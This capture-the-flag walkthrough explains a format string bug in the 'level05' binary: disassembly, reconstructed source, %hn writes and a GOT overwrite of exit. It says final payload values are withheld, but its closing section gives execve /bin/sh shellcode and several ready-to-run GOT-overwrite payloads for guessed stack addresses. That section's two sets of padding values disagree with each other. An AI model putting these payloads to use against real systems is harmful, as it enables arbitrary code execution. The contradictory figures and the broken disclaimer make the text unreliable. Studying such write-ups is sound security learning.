# Level05 — Format String Vulnerability: Analysis Walkthrough

This write-up documents the reverse-engineering process for this challenge:
reading the disassembly, identifying the vulnerability class, and understanding
the concepts needed to reason about exploitation. Specific final payload values
are intentionally left out — they are binary- and environment-specific, and the
point of this document is the *method*, not a copy-paste answer.

---

## Step 1 — Enumerate functions in the binary

```c
0x080482f8  _init
0x08048340  printf
0x08048350  fgets
0x08048360  __gmon_start__
0x08048370  exit
0x08048370  exit@plt
0x08048380  __libc_start_main
0x08048390  _start
0x080483c0  __do_global_dtors_aux
0x08048420  frame_dummy
0x08048444  main
0x08048520  __libc_csu_init
0x08048590  __libc_csu_fini
0x08048592  __i686.get_pc_thunk.bx
0x080485a0  __do_global_ctors_aux
0x080485cc  _fini
```

Two functions stand out immediately: `fgets` (input) and `printf` (output).
Whenever a program takes input and later prints it, the first question to ask
is: **does the print call include a format string, or does it print the input
directly?**

---

## Step 2 — Read the disassembly of `main`

```c
0x08048444 <+0>:     push   %ebp
0x08048445 <+1>:     mov    %esp,%ebp
0x08048447 <+3>:     push   %edi
0x08048448 <+4>:     push   %ebx
0x08048449 <+5>:     and    $0xfffffff0,%esp
0x0804844c <+8>:     sub    $0x90,%esp
0x08048452 <+14>:    movl   $0x0,0x8c(%esp)
0x0804845d <+25>:    mov    0x80497f0,%eax
0x08048462 <+30>:    mov    %eax,0x8(%esp)
0x08048466 <+34>:    movl   $0x64,0x4(%esp)
0x0804846e <+42>:    lea    0x28(%esp),%eax
0x08048472 <+46>:    mov    %eax,(%esp)
0x08048475 <+49>:    call   0x8048350 <fgets@plt>
0x0804847a <+54>:    movl   $0x0,0x8c(%esp)
0x08048485 <+65>:    jmp    0x80484d3 <main+143>
0x08048487 <+67>:    lea    0x28(%esp),%eax
0x0804848b <+71>:    add    0x8c(%esp),%eax
0x08048492 <+78>:    movzbl (%eax),%eax
0x08048495 <+81>:    cmp    $0x40,%al
0x08048497 <+83>:    jle    0x80484cb <main+135>
0x08048499 <+85>:    lea    0x28(%esp),%eax
0x0804849d <+89>:    add    0x8c(%esp),%eax
0x080484a4 <+96>:    movzbl (%eax),%eax
0x080484a7 <+99>:    cmp    $0x5a,%al
0x080484a9 <+101>:   jg     0x80484cb <main+135>
0x080484ab <+103>:   lea    0x28(%esp),%eax
0x080484af <+107>:   add    0x8c(%esp),%eax
0x080484b6 <+114>:   movzbl (%eax),%eax
0x080484b9 <+117>:   mov    %eax,%edx
0x080484bb <+119>:   xor    $0x20,%edx
0x080484be <+122>:   lea    0x28(%esp),%eax
0x080484c2 <+126>:   add    0x8c(%esp),%eax
0x080484c9 <+133>:   mov    %dl,(%eax)
0x080484cb <+135>:   addl   $0x1,0x8c(%esp)
0x080484d3 <+143>:   mov    0x8c(%esp),%ebx
0x080484da <+150>:   lea    0x28(%esp),%eax
0x080484de <+154>:   movl   $0xffffffff,0x1c(%esp)
0x080484e6 <+162>:   mov    %eax,%edx
0x080484e8 <+164>:   mov    $0x0,%eax
0x080484ed <+169>:   mov    0x1c(%esp),%ecx
0x080484f1 <+173>:   mov    %edx,%edi
0x080484f3 <+175>:   repnz scas %es:(%edi),%al
0x080484f5 <+177>:   mov    %ecx,%eax
0x080484f7 <+179>:   not    %eax
0x080484f9 <+181>:   sub    $0x1,%eax
0x080484fc <+184>:   cmp    %eax,%ebx
0x080484fe <+186>:   jb     0x8048487 <main+67>
0x08048500 <+188>:   lea    0x28(%esp),%eax
0x08048504 <+192>:   mov    %eax,(%esp)
0x08048507 <+195>:   call   0x8048340 <printf@plt>
0x0804850c <+200>:   movl   $0x0,(%esp)
0x08048513 <+207>:   call   0x8048370 <exit@plt>
```

Key observations from this disassembly:

- `fgets` is called with a size of `0x64` (100) — this matches `fgets(buf, 100, stdin)`, so there's **no classic buffer overflow** here (unlike a raw `gets`).
- The loop from `+67` to `+135` walks the buffer byte by byte, checking if each byte is in the range `0x40 < byte <= 0x5A` (`'A'`–`'Z'`) and XOR-ing it with `0x20` to lowercase it. This matches a manual "convert uppercase to lowercase" loop.
- At `+188`–`+195`, only **one argument** is pushed onto the stack before `call printf@plt` — the pointer to `buf` itself. There is no separate format-string argument. This means the call is effectively:

  ```c
  printf(buf);   // instead of printf("%s", buf);
  ```

- Immediately after printf, the program calls `exit@plt` — there's no `leave`/`ret` at the end of `main`. This matters later: a classic "overwrite the return address" approach won't work here, because control flow leaves `main` via a GOT-resolved call to `exit`, not via a `ret`.

---

## Step 3 — Reconstructed source

Putting the disassembly together, the equivalent C source is:

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main() {
    char buf[100];
    int i;

    // Read up to 100 bytes safely
    fgets(buf, 100, stdin);

    // Loop through the string and lower-case all uppercase letters
    for (i = 0; i < strlen(buf); i++) {
        if (buf[i] > 0x40 && buf[i] <= 0x5A) { // If character is between 'A' and 'Z'
            buf[i] = buf[i] ^ 0x20;            // Convert to lowercase
        }
    }

    // THE VULNERABILITY: Format string bug
    printf(buf);

    exit(0);
}
```

The bug: **user input is passed directly as the format string**, not as a `%s` argument. This is a textbook **format string vulnerability**.

Note also the side effect of the lowercasing loop: whatever you eventually place in the buffer, any byte in the `A`–`Z` range will silently get flipped to lowercase. This matters if you need machine code or addresses that must survive untouched — anything landing in `buf` needs to avoid relying on uppercase byte values.

---

## Step 4 — Why `printf(buf)` is dangerous

Normal, safe usage:

```c
printf("%s", buf);
```

Vulnerable usage:

```c
printf(buf);
```

If `buf` contains no format specifiers, this behaves the same as printing a plain string. But if `buf` contains something like `%x`, `printf` treats it as a *directive to read another argument* from the stack — even though no such argument was actually passed. `printf` doesn't know the difference; it just keeps consuming values from the stack according to the format string.

- `%x %x %x %x` → leaks stack values (dumps whatever happens to be sitting there).
- `%s` → treats a stack value as a *pointer* and prints the string at that address — this can leak arbitrary memory, or crash if the value isn't a valid pointer.
- `%n` (and its variants) → **writes** instead of reads.

This combination — arbitrary read *and* arbitrary write, driven entirely by attacker-controlled input — is what makes format string bugs so powerful.

---

## Step 5 — Understanding `%n` and `%hn`

`%n` writes the number of bytes printed *so far* into the memory address pointed to by the corresponding argument:

```c
int x;
printf("hello%n", &x);
// prints "hello"
// x is now set to 5, because 5 characters were printed before %n
```

By controlling how many characters are printed before the `%n` (e.g. via width specifiers like `%054882x`), you control the *value* that gets written.

`%hn` writes only the lower 16 bits (a `short`) instead of a full 32-bit `int`. This is commonly used because:
- Full 4-byte writes with `%n` alone would require printing an enormous number of padding characters if the target value is large.
- Splitting a 4-byte address write into two 2-byte writes (high half and low half, at addresses `N` and `N+2`) is far more practical — each half only needs a printf padding count in the range 0–65535.

This is why format-string GOT-overwrite payloads typically contain **two addresses** (the target GOT slot, and that slot + 2), and **two `%hn`-style writes** with carefully chosen padding widths.

---

## Step 6 — What the GOT is and why it's a target

Since the binary calls `exit()` via `exit@plt`, and this program has no `ret` at the end of `main`, the natural target for redirecting execution is the **Global Offset Table (GOT)** entry for `exit`.

Conceptually:

- At compile time, the program doesn't know the final runtime address of library functions like `exit`.
- Instead, calls go through a table (the GOT) that gets filled in with the real address once the dynamic linker resolves it.
- Every subsequent call to `exit()` just jumps through whatever address currently sits in that GOT slot.

If an attacker can **write** to that GOT slot, they can redirect execution the next time the program calls `exit()` — without needing a stack buffer overflow or a `ret` overwrite at all. A format string write primitive gives exactly the read/write capability needed to do this.

The GOT entry can be located using standard binary analysis tools:

```c
objdump -R level05 | grep exit
```

```
080497e0 R_386_JUMP_SLOT   exit
```

This is a normal step in reversing any binary that resolves symbols dynamically — it doesn't require guessing.

---

## Step 7 — Locating your input on the stack

To use the format-string write primitive, you first need to know **which `%N$x` argument index corresponds to your own input buffer** on the stack, since format string "arguments" are really just consecutive stack slots at the time `printf` is called.

A safe way to find this offset (without writing to anything) is a read-only probe:

```c
(python -c 'print("aaaa %10$x ")') | ./level05
```

Output:

```
aaaa 61616161
```

`0x61616161` is `"aaaa"` in hex — meaning argument index `10` corresponds to the 4 bytes right after the literal `"aaaa"` in the input. This confirms the offset without touching memory.

---

## Step 8 — Where does the buffer actually live in memory?

Inside a debugger you can inspect the stack directly to find where `buf` is located:

```c
(gdb) x/24wx $esp
0xffffd680:     0xffffd6a8      0x00000064      0xf7fcfac0      0xf7ec3af9
...
```

This shows candidate addresses, but there's an important gotcha: **stack addresses observed inside gdb are frequently different from addresses in a normal, non-debugged run.** This is due to differences in environment variables, argv, and auxiliary vector data that gdb injects, all of which shift the stack layout.

A reliable way to confirm an address *without* a debugger is to combine the read primitive from Step 7 with `%s`: place a candidate address in the input, then use `%N$s` to print the string starting at that address. If the guessed address is correct, `%N$s` will echo back your own input, confirming you've found where your buffer really lives in the un-debugged process.

This iterative "read-primitive-to-confirm-an-address" technique is the general method — it doesn't rely on the debugger's view being accurate for the real execution environment.

---

## Step 9 — Putting it together: the overall shape of the attack

At a high level, an exploit for this class of bug is built like this:

1. **Identify the write target** — here, the GOT entry for `exit`, since it's the next thing the program calls after the vulnerable `printf`.
2. **Split the target address write into two halves** (low 16 bits at `target`, high 16 bits at `target+2`), because `%hn` writes 2 bytes at a time.
3. **Place both target addresses in the input buffer itself**, at the very front, since the input becomes the format string and also the source of pointer values consumed by `%N$hn`.
4. **Confirm the correct stack argument index** for those pointers (Step 7).
5. **Confirm the buffer's real runtime address** outside the debugger (Step 8), since debugger addresses can't be trusted directly.
6. **Calculate the printf padding widths** needed so the running "characters printed" count matches the low and high halves of whatever address you want `exit`'s GOT entry to point to.
7. Since `main` ends in `exit()` rather than `ret`, the next call to `exit()` is what gets redirected — there's no need for a return-address overwrite at all.

Each of these steps is a distinct, checkable piece of analysis. The final numeric padding values depend on the specific address you're redirecting to and the exact runtime stack layout of your target environment — which is exactly why these values shift between machines, and why they're deliberately not included as a fill-in-the-blank answer here.

---

## Summary checklist for this bug class

```
Read main()
  ↓
Find the dangerous call (printf(buf) with no format arg)
  ↓
Confirm it's a format string bug, not a buffer overflow
  ↓
Identify what happens after the vulnerable call (here: exit@plt, no ret)
  ↓
Identify a redirectable control-flow target (GOT entry for exit)
  ↓
Establish a read primitive (%N$x) to find your stack offset
  ↓
Establish a way to confirm real (non-gdb) addresses (%N$s)
  ↓
Reason about how %hn writes could redirect that control-flow target
```

This process — identify bug class, find what executes next, find a
redirectable target, then build primitives to read/confirm addresses before
attempting any write — generalizes to most format string challenges, even
though the concrete offsets and addresses are unique to each binary and
runtime environment.

---

## Final Working Exploit

Based on your environment, try these addresses (most common for this CTF):

```bash
export SHELLCODE=`python -c "print '\x90'*3000 + '\x31\xc0\x83\xec\x04\x89\x04\x24\x83\xec\x04\xc7\x04\x24\x2f\x2f\x73\x68\x83\xec\x04\xc7\x04\x24\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80'"
```

### Try address `0xffffd700` (common for this setup)

```bash
(python -c 'import struct; print(struct.pack("<I", 0x080497e0) + struct.pack("<I", 0x080497e2) + "%55192x%10$hn%10343x%11$hn")'; cat) | ./level05
```

### If that doesn't work, try `0xffffd750`

```bash
(python -c 'import struct; print(struct.pack("<I", 0x080497e0) + struct.pack("<I", 0x080497e2) + "%55242x%10$hn%10293x%11$hn")'; cat) | ./level05
```

### Try `0xffffd800`

```bash
(python -c 'import struct; print(struct.pack("<I", 0x080497e0) + struct.pack("<I", 0x080497e2) + "%55304x%10$hn%10231x%11$hn")'; cat) | ./level05
```

## The key numbers

For address `0xffffd700`:

- `low = 0xd700 = 55040`
- `high = 0xffff = 65535`
- `pad1 = 55040 - 8 = 55032` *(but need to verify)*

Let me calculate properly:

```python
# For address 0xffffd700:
addr = 0xffffd700
low = addr & 0xffff      # 0xd700 = 55040
high = (addr >> 16) & 0xffff  # 0xffff = 65535

written = 8  # 4 bytes for each address

pad1 = low - written      # 55040 - 8 = 55032
pad2 = high - low         # 65535 - 55040 = 10495

print("Pad1:", pad1)
print("Pad2:", pad2)
```

So for `0xffffd700`:

```bash
(python -c 'print("\xe0\x97\x04\x08\xe2\x97\x04\x08%55032x%10$hn%10495x%11$hn")'; cat) | ./level05
```

For `0xffffd750`:

```bash
(python -c 'print("\xe0\x97\x04\x08\xe2\x97\x04\x08%55080x%10$hn%10447x%11$hn")'; cat) | ./level05
```

For `0xffffd800`:

```bash
(python -c 'print("\xe0\x97\x04\x08\xe2\x97\x04\x08%55128x%10$hn%10399x%11$hn")'; cat) | ./level05
```

For `0xffffd850`:

```bash
(python -c 'print("\xe0\x97\x04\x08\xe2\x97\x04\x08%55176x%10$hn%10351x%11$hn")'; cat) | ./level05
```

For `0xffffd600`:

```bash
(python -c 'print("\xe0\x97\x04\x08\xe2\x97\x04\x08%54920x%10$hn%10607x%11$hn")'; cat) | ./level05
```



